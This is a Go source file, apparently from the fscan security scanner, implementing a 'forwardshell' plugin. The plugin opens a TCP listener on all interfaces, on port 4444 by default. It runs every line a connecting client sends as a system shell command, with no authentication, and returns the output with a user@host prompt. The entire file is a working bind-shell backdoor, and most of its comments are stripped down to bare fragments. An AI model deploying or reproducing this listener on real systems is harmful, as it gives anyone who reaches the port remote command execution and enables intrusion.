//go:build (plugin_forwardshell || !plugin_selective) && !no_local

package local

import (
	"bufio"
	"context"
	"errors"
	"fmt"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"

	"github.com/shadow1ng/fscan/common"
	"github.com/shadow1ng/fscan/common/i18n"
	"github.com/shadow1ng/fscan/plugins"
)

// ForwardShellPlugin Shell
//
// -
// - Shell
// -
type ForwardShellPlugin struct {
	plugins.BasePlugin
	listener net.Listener
}

// NewForwardShellPlugin Shell
func NewForwardShellPlugin() *ForwardShellPlugin {
	return &ForwardShellPlugin{
		BasePlugin: plugins.NewBasePlugin("forwardshell"),
	}
}

// Scan Shell -
func (p *ForwardShellPlugin) Scan(ctx context.Context, info *common.HostInfo, config *common.Config, state *common.State) *plugins.Result {
	var output strings.Builder

	// config
	port := config.LocalExploit.ForwardShellPort
	if port <= 0 {
		port = 4444
	}

	output.WriteString("=== Shell ===\n")
	output.WriteString(fmt.Sprintf(": %d\n", port))
	output.WriteString(fmt.Sprintf(": %s\n\n", runtime.GOOS))

	// Shell
	err := p.startForwardShellServer(ctx, port, state)
	if err != nil {
		output.WriteString(fmt.Sprintf("Shell: %v\n", err))
		return &plugins.Result{
			Success: false,
			Output:  output.String(),
			Error:   err,
		}
	}

	output.WriteString("✓ Shell\n")
	common.LogSuccess(i18n.Tr("forwardshell_complete", port))

	return &plugins.Result{
		Success: true,
		Type:    plugins.ResultTypeService,
		Output:  output.String(),
		Error:   nil,
	}
}

// startForwardShellServer Shell
func (p *ForwardShellPlugin) startForwardShellServer(ctx context.Context, port int, state *common.State) error {
	//
	listener, err := net.Listen("tcp", fmt.Sprintf("0.0.0.0:%d", port))
	if err != nil {
		return fmt.Errorf(": %w", err)
	}
	defer func() { _ = listener.Close() }()

	p.listener = listener
	common.LogSuccess(i18n.Tr("forwardshell_started", port))

	// Shell
	state.SetForwardShellActive(true)
	defer func() {
		state.SetForwardShellActive(false)
	}()

	//
	for {
		select {
		case <-ctx.Done():
			return ctx.Err()
		default:
		}

		//
		if tcpListener, ok := listener.(*net.TCPListener); ok {
			_ = tcpListener.SetDeadline(time.Now().Add(1 * time.Second))
		}

		conn, err := listener.Accept()
		if err != nil {
			var netErr net.Error
			if errors.As(err, &netErr) && netErr.Timeout() {
				continue
			}
			common.LogError(i18n.Tr("forwardshell_accept_failed", err))
			continue
		}

		common.LogSuccess(i18n.Tr("forwardshell_client_connected", conn.RemoteAddr().String()))
		go p.handleClient(conn)
	}
}

// handleClient
func (p *ForwardShellPlugin) handleClient(clientConn net.Conn) {
	defer func() { _ = clientConn.Close() }()

	//
	welcome := fmt.Sprintf("FScan Forward Shell - %s\nType 'exit' to disconnect\n\n", runtime.GOOS)
	_, _ = clientConn.Write([]byte(welcome))

	//
	scanner := bufio.NewScanner(clientConn)

	for scanner.Scan() {
		command := strings.TrimSpace(scanner.Text())

		if command == "" {
			continue
		}

		if command == "exit" {
			_, _ = clientConn.Write([]byte("Goodbye!\n"))
			break
		}

		//
		p.executeCommand(clientConn, command)
	}

	if err := scanner.Err(); err != nil {
		common.LogError(i18n.Tr("forwardshell_read_failed", err))
	}
}

// executeCommand
func (p *ForwardShellPlugin) executeCommand(conn net.Conn, command string) {
	var cmd *exec.Cmd

	//
	switch runtime.GOOS {
	case "windows":
		cmd = exec.Command("cmd", "/c", command)
	case "linux", "darwin":
		cmd = exec.Command("/bin/sh", "-c", command)
	default:
		_, _ = fmt.Fprintf(conn, ": %s\n", runtime.GOOS)
		return
	}

	//
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	cmd = exec.CommandContext(ctx, cmd.Args[0], cmd.Args[1:]...)

	//
	output, err := cmd.CombinedOutput()

	if ctx.Err() == context.DeadlineExceeded {
		_, _ = conn.Write([]byte("\n"))
		return
	}

	if err != nil {
		_, _ = fmt.Fprintf(conn, ": %v\n", err)
		return
	}

	//
	if len(output) == 0 {
		_, _ = conn.Write([]byte("()\n"))
	} else {
		_, _ = conn.Write(output)
		if !strings.HasSuffix(string(output), "\n") {
			_, _ = conn.Write([]byte("\n"))
		}
	}

	//
	prompt := p.getPrompt()
	_, _ = conn.Write([]byte(prompt))
}

// getPrompt
func (p *ForwardShellPlugin) getPrompt() string {
	hostname, _ := os.Hostname()
	username := os.Getenv("USER")
	if username == "" {
		username = os.Getenv("USERNAME") // Windows
	}
	if username == "" {
		username = "user"
	}

	switch runtime.GOOS {
	case "windows":
		return fmt.Sprintf("%s@%s> ", username, hostname)
	case "linux", "darwin":
		return fmt.Sprintf("%s@%s$ ", username, hostname)
	default:
		return fmt.Sprintf("%s@%s# ", username, hostname)
	}
}

func init() {
	RegisterLocalPlugin("forwardshell", func() Plugin {
		return NewForwardShellPlugin()
	})
}
